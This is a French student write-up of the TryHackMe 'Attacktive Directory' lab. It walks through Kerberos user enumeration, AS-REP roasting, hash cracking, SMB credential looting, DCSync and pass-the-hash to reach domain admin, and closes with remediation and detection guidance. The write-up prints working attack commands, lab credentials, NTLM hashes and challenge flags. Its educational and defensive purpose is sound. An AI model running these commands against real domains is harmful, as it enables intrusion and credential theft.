# Write-up détaillé — TryHackMe : Attacktive Directory

> **Projet :** Ethical Hacking — Advanced Active Directory Penetration Testing
> **Réalisé par :** ESSALMI Abderrazzak · BOUKHRAZ Mamoune
> **Présenté à :** Dr. MACHROUH Zineb
> **Établissement :** EMSI
>
> **Machine :** TryHackMe — *Attacktive Directory* · **Difficulté :** Medium
> **Cible :** Windows Server 2019 (contrôleur de domaine) · **Domaine :** `spookysec.local` · **NetBIOS :** `THM-AD`
> **Attaquant :** Kali Linux (via VPN TryHackMe)

---

## ⚖️ Avertissement légal

Toutes les manipulations décrites dans ce document ont été réalisées
**exclusivement** dans un laboratoire d'entraînement **autorisé** (TryHackMe),
sur une machine mise à disposition à des fins pédagogiques. Reproduire ces
techniques sur un système sans autorisation écrite est **illégal**.

---

## 📑 Sommaire

1. [Introduction](#1-introduction)
2. [Rappels théoriques indispensables](#2-rappels-théoriques-indispensables)
3. [Vue d'ensemble de la chaîne d'attaque](#3-vue-densemble-de-la-chaîne-dattaque)
4. [Phase 0 — Mise en place](#4-phase-0--mise-en-place)
5. [Phase 1 — Reconnaissance (nmap)](#5-phase-1--reconnaissance-nmap)
6. [Phase 2 — Énumération des utilisateurs (Kerbrute)](#6-phase-2--énumération-des-utilisateurs-kerbrute)
7. [Phase 3 — AS-REP Roasting](#7-phase-3--as-rep-roasting)
8. [Phase 4 — Cassage du hash (Hashcat)](#8-phase-4--cassage-du-hash-hashcat)
9. [Phase 5 — Mouvement latéral (SMB)](#9-phase-5--mouvement-latéral-smb)
10. [Phase 6 — Élévation de privilèges (DCSync)](#10-phase-6--élévation-de-privilèges-dcsync)
11. [Phase 7 — Compromission (Pass-the-Hash)](#11-phase-7--compromission-pass-the-hash)
12. [Récapitulatif & flags](#12-récapitulatif--flags)
13. [Analyse des vulnérabilités](#13-analyse-des-vulnérabilités)
14. [Remédiation détaillée (avant / après)](#14-remédiation-détaillée-avant--après)
15. [Détection & supervision](#15-détection--supervision)
16. [Conclusion](#16-conclusion)
17. [Annexes](#17-annexes)

---

## 1. Introduction

**Active Directory (AD)** est le service d'annuaire de Microsoft : il centralise
l'authentification et l'autorisation de l'ensemble d'un réseau d'entreprise
(utilisateurs, ordinateurs, groupes, stratégies). Parce qu'il est au cœur de
l'identité, **sa compromission équivaut souvent à la compromission de tout le
système d'information**.

La machine *Attacktive Directory* de TryHackMe simule un contrôleur de domaine
Windows Server réaliste contenant plusieurs **mauvaises configurations
volontaires**. L'objectif de ce write-up est de montrer, étape par étape et de
façon pédagogique, comment un attaquant **sans aucun identifiant initial**
parvient à obtenir les privilèges les plus élevés du domaine
(**Administrator / Domain Admin**), puis d'expliquer **comment s'en protéger**.

![Machine Attacktive Directory sur TryHackMe](images/machine_thm.png)

---

## 2. Rappels théoriques indispensables

Avant la pratique, voici les notions clés mobilisées dans ce write-up.

### 2.1 Contrôleur de domaine (DC)
Un **Domain Controller** est le serveur qui héberge la base Active Directory
(fichier **`NTDS.dit`**). Il exécute un ensemble de services reconnaissables :

| Port | Service | Rôle |
|---|---|---|
| 53 | DNS | résolution de noms du domaine |
| 88 | **Kerberos** | authentification |
| 389 / 636 | **LDAP / LDAPS** | annuaire |
| 445 | **SMB** | partages de fichiers |
| 3268 | Global Catalog | recherche dans la forêt |
| 5985 | **WinRM** | administration à distance (PowerShell) |

La présence simultanée de **88 + 389 + 445** est la signature d'un DC.

### 2.2 Kerberos et la pré-authentification
Kerberos est le protocole d'authentification par défaut d'AD. De façon
simplifiée :

1. Le client envoie une requête **AS-REQ** au KDC (le DC) pour obtenir un ticket
   initial (**TGT**).
2. Normalement, le client doit **prouver qu'il connaît le mot de passe** en
   chiffrant un horodatage avec la clé dérivée de ce mot de passe : c'est la
   **pré-authentification**.
3. Le KDC répond par un **AS-REP** contenant le TGT.

> 🔑 **Le point faible :** si un compte a l'option
> *« Does not require Kerberos pre-authentication »* activée, le KDC renvoie un
> **AS-REP sans vérifier le mot de passe**. Or une partie de cet AS-REP est
> chiffrée avec la clé du compte → un attaquant peut la récupérer et la
> **casser hors ligne**. C'est l'**AS-REP Roasting**.

### 2.3 NTLM et le Pass-the-Hash
Windows ne stocke pas les mots de passe en clair mais leur **empreinte (hash)
NTLM**. Problème : avec NTLM, **le hash seul suffit pour s'authentifier** — il
n'est pas nécessaire de connaître le mot de passe en clair. Rejouer un hash
pour ouvrir une session s'appelle le **Pass-the-Hash (PtH)**.

### 2.4 DCSync
Pour répliquer leur base entre eux, les contrôleurs de domaine utilisent le
protocole **DRSUAPI** (droits *Replicating Directory Changes* / *…-All*).
Si un **compte ordinaire** possède ces droits par erreur, il peut
**demander au DC une copie des empreintes de tous les comptes**, y compris
celui de l'Administrateur et de `krbtgt`. C'est l'attaque **DCSync**.

---

## 3. Vue d'ensemble de la chaîne d'attaque

![Chaîne d'attaque](images/attack_chain.png)

En résumé : **reconnaissance → énumération → AS-REP Roasting → cassage →
mouvement latéral → DCSync → Pass-the-Hash → Domain Admin.**

---

## 4. Phase 0 — Mise en place

### Objectif
Se connecter au laboratoire et vérifier que la cible est joignable.

### Commandes
```bash
# Connexion au VPN TryHackMe (ouvre le tunnel tun1)
sudo openvpn thm.ovpn

# Variables de travail
export TARGET=10.129.145.130        # IP de la machine (varie à chaque déploiement)
export DOMAIN=spookysec.local
mkdir -p ~/THM/AttacktiveDirectory && cd ~/THM/AttacktiveDirectory

# Vérification de la connectivité
ping -c 2 $TARGET
```

### Capture
![Connexion VPN et machine démarrée](images/00_vpn_room.png)

### Analyse
Le `ping` qui répond confirme que le tunnel VPN fonctionne et que la cible est
active. On peut commencer la reconnaissance.

> 💡 **Astuce traçabilité :** toute la session a été enregistrée avec la commande
> `script`, qui journalise chaque commande **et sa sortie** dans un fichier —
> parfait comme preuve pour le rapport (voir [Annexes](#17-annexes)).

---

## 5. Phase 1 — Reconnaissance (nmap)

### Objectif
Découvrir les ports/services ouverts et confirmer le rôle de la machine.

### Concept
`nmap -sC -sV` lance les scripts par défaut (`-sC`) et la détection de versions
(`-sV`). Sur un DC, la sortie révèle les services Kerberos/LDAP/SMB et, très
utile, le **nom du domaine** et le **nom NetBIOS**.

### Commande
```bash
nmap -sC -sV -T4 $TARGET -oN nmap_initial.txt
```

### Sortie (extrait)
```
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
139/445  open  netbios / microsoft-ds
389/3268 open  ldap          Domain: spookysec.local
3389/tcp open  ms-wbt-server Target_Name: THM-AD
                             DNS_Computer_Name: AttacktiveDirectory.spookysec.local
5985/tcp open  http (WinRM)
```

### Capture
![Scan nmap](images/01_nmap.png)

### Analyse
- **Kerberos (88) + LDAP (389) + SMB (445)** → c'est un **contrôleur de domaine**.
- **Domaine :** `spookysec.local` · **NetBIOS :** `THM-AD`.
- **WinRM (5985)** ouvert : ce sera notre porte d'entrée finale (Pass-the-Hash).

> **Réponses Task 3 (THM) :** outil 139/445 → `enum4linux` · NetBIOS-Domain →
> `THM-AD` · TLD à éviter → `.local`.

---

## 6. Phase 2 — Énumération des utilisateurs (Kerbrute)

### Objectif
Obtenir une liste de **comptes réellement existants** dans le domaine, sans
connaître aucun mot de passe.

### Concept
Quand on envoie une **AS-REQ** pour un utilisateur, le KDC répond
différemment selon que le compte **existe** (`KRB5KDC_ERR_PREAUTH_REQUIRED`) ou
**n'existe pas** (`KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN`). `kerbrute` exploite cette
différence pour **énumérer** les comptes valides — **sans tentative de mot de
passe**, donc **sans risque de verrouillage**.

### Préparation des listes
![Wordlists](images/0b_wordlists.png)

```bash
# Listes adaptées au domaine (dépôt public Sq00ky/attacktive-directory-tools)
wc -l userlist.txt passwordlist.txt
# userlist.txt : 73317 lignes | passwordlist.txt : 70188 lignes
```

### Commande
```bash
kerbrute userenum --dc $TARGET -d $DOMAIN userlist.txt -t 80
```

### Sortie (extrait)
```
[+] VALID USERNAME:  svc-admin@spookysec.local
[+] VALID USERNAME:  backup@spookysec.local
[+] VALID USERNAME:  james@spookysec.local
[+] VALID USERNAME:  robin@spookysec.local
[+] VALID USERNAME:  administrator@spookysec.local
[+] VALID USERNAME:  paradox@spookysec.local
```

### Capture
![Kerbrute](images/03_kerbrute.png)

### Analyse
Deux comptes attirent l'attention : **`svc-admin`** (compte de *service*, souvent
mal configuré) et **`backup`** (compte de *sauvegarde*, souvent surprivilégié).
Ils seront nos cibles.

> **Réponses Task 4 :** sous-commande → `userenum` · comptes notables →
> `svc-admin` et `backup`.

---

## 7. Phase 3 — AS-REP Roasting

### Objectif
Récupérer l'empreinte du mot de passe de `svc-admin` **sans authentification**.

### Concept
`svc-admin` a l'option *« ne nécessite pas la pré-authentification Kerberos »*.
On demande donc un **AS-REP** : le KDC le renvoie, et il contient un bloc
chiffré avec la clé dérivée du mot de passe du compte. Cette donnée est
**cassable hors ligne** (Phase 4).

### Commande
```bash
impacket-GetNPUsers $DOMAIN/svc-admin -no-pass -dc-ip $TARGET \
    -format hashcat -outputfile svc-admin.hash
```

### Sortie
```
[*] Getting TGT for svc-admin
$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:59f16039656abe50279277983e8b396e$f70ed03e...
```

### Capture
![AS-REP hash](images/04_asrep_hash.png)

### Analyse
Le préfixe **`$krb5asrep$23$`** indique un ticket AS-REP de type `etype 23`
(RC4-HMAC), qui correspond au **mode Hashcat 18200**. On a obtenu une empreinte
exploitable **sans jamais fournir de mot de passe** — c'est tout l'intérêt (et
le danger) de l'AS-REP Roasting.

> **Réponses Task 5 (début) :** compte interrogeable → `svc-admin` · type →
> `Kerberos 5 AS-REP (etype 23)` · mode Hashcat → `18200`.

---

## 8. Phase 4 — Cassage du hash (Hashcat)

### Objectif
Retrouver le mot de passe en clair de `svc-admin`.

### Concept
Hashcat teste chaque mot de passe de la liste : il dérive la clé, déchiffre le
bloc de l'AS-REP et vérifie la cohérence. Dès qu'un candidat fonctionne, le mot
de passe est trouvé. Le **mode 18200** cible précisément les AS-REP.

### Commande
```bash
hashcat -m 18200 svc-admin.hash passwordlist.txt --force
hashcat -m 18200 svc-admin.hash passwordlist.txt --show
```

### Sortie
```
$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:...:management2005
```

### Capture
![Hashcat crack](images/05_hashcat_crack.png)

### Résultat
> 🔓 **`svc-admin : management2005`**

### Analyse
Le mot de passe figurait dans un dictionnaire courant : **mot de passe faible**
sur un compte de service. On dispose désormais d'un **premier accès authentifié**
au domaine.

> **Réponse Task 5 (fin) :** mot de passe → `management2005`.

---

## 9. Phase 5 — Mouvement latéral (SMB)

### Objectif
Réutiliser `svc-admin` pour trouver des informations menant à un autre compte.

### Concept
Les partages SMB (`445`) contiennent souvent des fichiers oubliés. On liste les
partages accessibles, puis on explore ceux en lecture.

### Commandes
```bash
# Lister les partages et les droits
smbmap -u svc-admin -p management2005 -d $DOMAIN -H $TARGET
```

### Capture — partages
![Partages SMB](images/06a_smb_shares.png)

```
ADMIN$   NO ACCESS      IPC$      READ ONLY
backup   READ ONLY <--  NETLOGON  READ ONLY
C$       NO ACCESS      SYSVOL    READ ONLY
```

Le partage **`backup`** est accessible : on y récupère un fichier.

```bash
smbclient //$TARGET/backup -U "$DOMAIN/svc-admin%management2005" -c 'get backup_credentials.txt'
cat backup_credentials.txt
# YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw
cat backup_credentials.txt | base64 -d ; echo
# backup@spookysec.local:backup2517860
```

### Capture — identifiants décodés
![Identifiants backup décodés](images/06c_decoded_creds.png)

### Résultat
> 🔓 **`backup : backup2517860`**

### Analyse
Les identifiants étaient **stockés en clair**, simplement **encodés en Base64**
(réversible, ce n'est **pas** du chiffrement). C'est une très mauvaise pratique
fréquente dans la vraie vie.

> **Réponses Task 6 :** utilitaire → `smbclient` / `smbmap` · option de listing →
> `-L` · nombre de partages → `6` · partage utile → `backup` · contenu décodé →
> `backup@spookysec.local:backup2517860`.

---

## 10. Phase 6 — Élévation de privilèges (DCSync)

### Objectif
Obtenir les empreintes de **tous** les comptes, dont l'Administrateur.

### Concept
Le compte `backup` possède (par mauvaise configuration) la permission
**Replicating Directory Changes (-All)**. Cette permission, normalement réservée
aux DC, lui permet de **se faire passer pour un contrôleur de domaine** et de
demander la réplication de l'annuaire : c'est l'attaque **DCSync**, qui extrait
le contenu de `NTDS.dit` **sans toucher au disque du serveur**.

### Commande
```bash
impacket-secretsdump $DOMAIN/backup:backup2517860@$TARGET
```

### Sortie (extrait)
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:0e2eb8158c27bed09861033026be4c21:::
spookysec.local\svc-admin:1114:...:fc0f1e5359e372aa1f69147375ba6809:::
spookysec.local\backup:1118:...:19741bde08e135f4b40f1ca9aab45538:::
```

### Capture
![secretsdump DCSync](images/07_secretsdump.png)

### Résultat
> 🔑 **Hash NTLM Administrator = `0e0363213e37b94221497260b0bcb4fc`**

### Analyse
Le format de chaque ligne est `user:RID:LM:NT:::`. Le champ qui nous intéresse
est le **4ᵉ** (empreinte **NT**). On note aussi le hash de **`krbtgt`** :
le posséder permettrait de forger des **Golden Tickets** (persistance totale).

> **Réponses Task 7 :** méthode de dump → **DCSync** (`secretsdump`) · hash
> Administrator → `0e0363213e37b94221497260b0bcb4fc` · auth sans mot de passe →
> **Pass-the-Hash** · option Evil-WinRM pour un hash → `-H`.

---

## 11. Phase 7 — Compromission (Pass-the-Hash)

### Objectif
Ouvrir une session **Administrateur** sur le DC avec le hash (sans le mot de passe).

### Concept
WinRM (5985) accepte l'authentification NTLM. Avec **Evil-WinRM** et l'option
**`-H`**, on fournit directement le **hash NT** : c'est le **Pass-the-Hash**.

### Commande
```bash
evil-winrm -i $TARGET -u Administrator -H 0e0363213e37b94221497260b0bcb4fc
```

Puis, dans le shell :
```powershell
whoami
# thm-ad\administrator
Get-ChildItem C:\Users\*\Desktop\*.txt -Recurse | % { $_.FullName; Get-Content $_.FullName }
```

### Capture
![Evil-WinRM Pass-the-Hash](images/08a_evilwinrm.png)

### Résultat
> 👑 **`whoami` → `thm-ad\administrator` : le domaine est entièrement compromis.**

### Analyse
Le simple **hash NTLM** a suffi pour obtenir un shell administrateur : c'est
toute la dangerosité de NTLM/PtH. À ce stade, l'attaquant contrôle le DC, donc
l'ensemble du domaine.

---

## 12. Récapitulatif & flags

### Identifiants obtenus

| Compte | Secret | Origine |
|---|---|---|
| `svc-admin` | `management2005` | AS-REP Roasting + Hashcat |
| `backup` | `backup2517860` | Partage SMB (Base64) |
| `Administrator` | NTLM `0e0363213e37b94221497260b0bcb4fc` | DCSync |

### Flags (Task 8)

| Compte | Fichier | Flag |
|---|---|---|
| svc-admin | `C:\Users\svc-admin\Desktop\user.txt.txt` | `TryHackMe{K3rb3r0s_Pr3_4uth}` |
| backup | `C:\Users\backup\Desktop\PrivEsc.txt` | `TryHackMe{B4ckM3UpSc0tty!}` |
| Administrator | `C:\Users\Administrator\Desktop\root.txt` | `TryHackMe{4ctiveD1rectoryM4st3r}` |

---

## 13. Analyse des vulnérabilités

| # | Vulnérabilité | Cause | Gravité | MITRE ATT&CK |
|---|---|---|---|---|
| V1 | Énumération d'utilisateurs Kerberos | Réponses KDC distinctes | Moyenne | T1589 / T1087 |
| V2 | Pré-authentification Kerberos désactivée | Attribut `DONT_REQ_PREAUTH` | **Élevée** | **T1558.004** |
| V3 | Mot de passe faible (`management2005`) | Politique de mdp laxiste | Élevée | T1110 |
| V4 | Identifiants en clair (Base64) dans un partage | Mauvaise hygiène | Élevée | T1552.001 |
| V5 | Permission DCSync sur compte non Tier-0 | ACL mal attribuée | **Critique** | **T1003.006** |
| V6 | Authentification NTLM par hash | Protocole hérité | **Critique** | **T1550.002** |

---

## 14. Remédiation détaillée (avant / après)

| Faiblesse | État vulnérable | Correctif (exemple) |
|---|---|---|
| Pré-auth Kerberos (V2) | Désactivée sur `svc-admin` | `Set-ADAccountControl svc-admin -DoesNotRequirePreAuth $false` ; auditer périodiquement |
| Mot de passe faible (V3) | En dictionnaire | Politique ≥ 14–25 caractères ; **gMSA** pour les comptes de service |
| Énumération (V1) | Sans limite | Surveillance SIEM ; alertes sur rafales d'**AS-REQ** |
| Secrets en clair (V4) | Fichier Base64 | Interdire les secrets dans les partages ; **LAPS** / coffre-fort ; durcir les ACL |
| DCSync (V5) | `backup` a la réplication | Retirer `Replicating Directory Changes(-All)` ; **modèle de tiering** AD |
| Pass-the-Hash (V6) | NTLM accepté | **Protected Users**, **Credential Guard**, réduction/désactivation de NTLM |

### Validation après correction
Après application, la chaîne doit **échouer** aux points clés :
1. `GetNPUsers` ne renvoie plus de hash (pré-auth active) ;
2. le dictionnaire ne casse plus le mot de passe (politique renforcée) ;
3. `secretsdump` est **refusé** (permission de réplication retirée) ;
4. le Pass-the-Hash est bloqué (Protected Users / NTLM désactivé).
La comparaison *avant / après* démontre l'efficacité des mesures.

---

## 15. Détection & supervision

| Technique | Trace côté Windows |
|---|---|
| Énumération Kerberos / AS-REP Roasting | **Event ID 4768** (TGT demandé), pic d'échecs de pré-auth |
| Accès SMB anormal | **Event ID 5140 / 5145** (accès à un partage) |
| DCSync | **Event ID 4662** avec le GUID de *Replicating Directory Changes* depuis une IP non-DC |
| Pass-the-Hash / WinRM | **Event ID 4624** type 3 (NTLM), connexions WinRM inhabituelles |

Recommandation : centraliser ces journaux dans un **SIEM** et créer des règles
d'alerte dédiées (surtout pour le 4662 → DCSync, signal très fort).

---

## 16. Conclusion

Partant d'un **simple accès réseau** et **sans aucun identifiant**, nous avons
obtenu les privilèges **d'administrateur du domaine** en enchaînant **six
faiblesses** : énumération Kerberos, AS-REP Roasting, mot de passe faible,
secret stocké en clair, permission de réplication mal attribuée et acceptation
de NTLM.

La leçon essentielle : **la compromission d'un domaine résulte rarement d'une
faille unique, mais de l'enchaînement de petites erreurs de configuration**. La
défense repose donc sur une **réduction systématique de la surface d'attaque** :
durcissement de Kerberos, hygiène des mots de passe et des comptes de service,
**principe du moindre privilège** sur les ACL et les permissions de réplication,
et **limitation de NTLM**. Chacune de ces mesures brise un maillon de la chaîne.

---

## 17. Annexes

### A. Journal de session (preuve)
Toutes les commandes et sorties réelles ont été enregistrées en direct avec
l'utilitaire `script` :
```
~/THM/AttacktiveDirectory/walkthrough_AttacktiveDirectory.log
```
Lecture propre (sans codes couleur ANSI) :
```bash
sed 's/\x1b\[[0-9;]*m//g' walkthrough_AttacktiveDirectory.log | less
```

### B. Outils utilisés
`nmap`, `kerbrute`, `impacket-GetNPUsers`, `hashcat`, `smbmap`, `smbclient`,
`impacket-secretsdump`, `evil-winrm`.

### C. Références
- TryHackMe — Room *Attacktive Directory*.
- MITRE ATT&CK : T1558.004 (AS-REP Roasting), T1003.006 (DCSync), T1550.002 (Pass-the-Hash).
- Microsoft Docs — Active Directory Domain Services, Kerberos Authentication.
- Documentations : Impacket, Hashcat, Kerbrute, Evil-WinRM.
